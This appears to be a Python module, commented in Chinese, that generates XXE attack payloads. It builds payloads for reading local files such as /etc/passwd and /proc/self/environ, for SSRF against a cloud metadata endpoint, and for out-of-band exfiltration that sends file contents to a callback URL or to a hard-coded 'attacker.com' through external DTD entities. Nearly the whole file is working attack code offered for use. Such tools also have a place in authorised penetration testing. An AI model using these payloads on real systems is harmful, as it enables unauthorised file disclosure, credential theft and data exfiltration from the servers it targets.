"""
XXE Payload Generator
生成XXE (XML External Entity) payload
"""

from typing import List


class XXEPayloadGenerator:
    """XXE Payload生成器"""
    
    def generate_file_read(self, file_path: str) -> str:
        """
        生成文件读取payload
        
        Args:
            file_path: 要读取的文件路径
        
        Returns:
            XXE payload
        """
        payload = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ELEMENT foo ANY>
<!ENTITY xxe SYSTEM "file://{file_path}">
]>
<foo>&xxe;</foo>'''
        return payload
    
    def generate_ssrf(self, target_url: str) -> str:
        """
        生成SSRF payload
        
        Args:
            target_url: 目标URL
        
        Returns:
            XXE payload
        """
        payload = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ELEMENT foo ANY>
<!ENTITY xxe SYSTEM "{target_url}">
]>
<foo>&xxe;</foo>'''
        return payload
    
    def generate_dtd_callback(self, callback_url: str, file_path: str = '/etc/hostname') -> tuple[str, str]:
        """
        生成DTD回调payload
        
        Args:
            callback_url: 回调URL
            file_path: 要读取的文件
        
        Returns:
            (XML payload, DTD content)
        """
        xml_payload = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ENTITY % dtd SYSTEM "{callback_url}/evil.dtd">
%dtd;
%all;
]>
<foo>&send;</foo>'''
        
        dtd_content = f'''<!ENTITY % file SYSTEM "file://{file_path}">
<!ENTITY % all "<!ENTITY send SYSTEM '{callback_url}?data=%file;'>">'''
        
        return xml_payload, dtd_content
    
    def generate_parameter_entity(self, file_path: str) -> str:
        """
        生成参数实体payload
        
        Args:
            file_path: 要读取的文件路径
        
        Returns:
            XXE payload
        """
        payload = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ENTITY % file SYSTEM "file://{file_path}">
<!ENTITY % dtd "<!ENTITY &#x25; send SYSTEM 'http://attacker.com/?%file;'>">
%dtd;
%send;
]>
<foo>test</foo>'''
        return payload
    
    def generate_blind_xxe(self, callback_url: str) -> str:
        """
        生成盲XXE payload
        
        Args:
            callback_url: 回调URL
        
        Returns:
            XXE payload
        """
        payload = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ENTITY % xxe SYSTEM "{callback_url}">
%xxe;
]>
<foo>test</foo>'''
        return payload
    
    def generate_common_files(self) -> List[str]:
        """
        生成常见文件读取payload列表
        
        Returns:
            Payload列表
        """
        common_files = [
            '/etc/passwd',
            '/etc/hostname',
            '/etc/issue',
            '/etc/hosts',
            '/proc/self/environ',
            '/proc/self/cmdline',
            'C:\\Windows\\win.ini',
            'C:\\Windows\\System32\\drivers\\etc\\hosts',
        ]
        
        payloads = []
        for file_path in common_files:
            payloads.append(self.generate_file_read(file_path))
        
        return payloads


# 测试代码
if __name__ == '__main__':
    generator = XXEPayloadGenerator()
    
    print("=== File Read Payload ===")
    file_payload = generator.generate_file_read('/etc/hostname')
    print(file_payload)
    
    print("\n=== SSRF Payload ===")
    ssrf_payload = generator.generate_ssrf('http://169.254.169.254/latest/meta-data/')
    print(ssrf_payload)
    
    print("\n=== DTD Callback Payload ===")
    xml, dtd = generator.generate_dtd_callback('http://callback.server', '/etc/hostname')
    print("XML:")
    print(xml)
    print("\nDTD:")
    print(dtd)
    
    print("\n✅ XXE Payload Generator测试完成！")
